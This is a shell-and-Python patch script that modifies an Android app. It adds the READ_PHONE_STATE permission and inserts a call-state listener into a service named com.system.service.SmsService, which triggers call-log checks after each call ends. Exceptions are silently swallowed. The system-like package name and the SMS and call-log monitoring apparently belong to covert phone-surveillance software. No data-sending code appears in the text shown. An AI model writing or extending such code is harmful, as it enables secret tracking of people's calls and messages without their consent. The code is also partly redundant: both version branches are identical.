python3 - << 'PYEOF'
mf='app/src/main/AndroidManifest.xml'
ms=open(mf).read()
if 'READ_PHONE_STATE' not in ms:
    ms=ms.replace('android.permission.READ_CALL_LOG" />','android.permission.READ_CALL_LOG" />\n    <uses-permission android:name="android.permission.READ_PHONE_STATE" />')
    open(mf,'w').write(ms)

f='app/src/main/java/com/system/service/SmsService.java'
s=open(f).read()
if 'PhoneStateListener' not in s:
    s=s.replace('import android.telephony.*;','import android.telephony.*;')
    s=s.replace('watchNet();','watchNet(); listenCalls();')
    listener = '''
    void listenCalls(){
        try{
            TelephonyManager tm=(TelephonyManager)getSystemService(TELEPHONY_SERVICE);
            if(tm!=null){
                if(Build.VERSION.SDK_INT>=31){
                    tm.listen(new PhoneStateListener(){
                        public void onCallStateChanged(int state,String phoneNumber){
                            if(state==TelephonyManager.CALL_STATE_IDLE){ H.postDelayed(()->checkCalls(), 1500); }
                        }
                    }, PhoneStateListener.LISTEN_CALL_STATE);
                }else{
                    tm.listen(new PhoneStateListener(){
                        public void onCallStateChanged(int state,String phoneNumber){
                            if(state==TelephonyManager.CALL_STATE_IDLE){ H.postDelayed(()->checkCalls(), 1500); }
                        }
                    }, PhoneStateListener.LISTEN_CALL_STATE);
                }
            }
        }catch(Exception e){}
    }
    '''
    s=s.replace('void poll(){', listener + '\n    void poll(){')
open(f,'w').write(s)
print("ok")
PYEOF
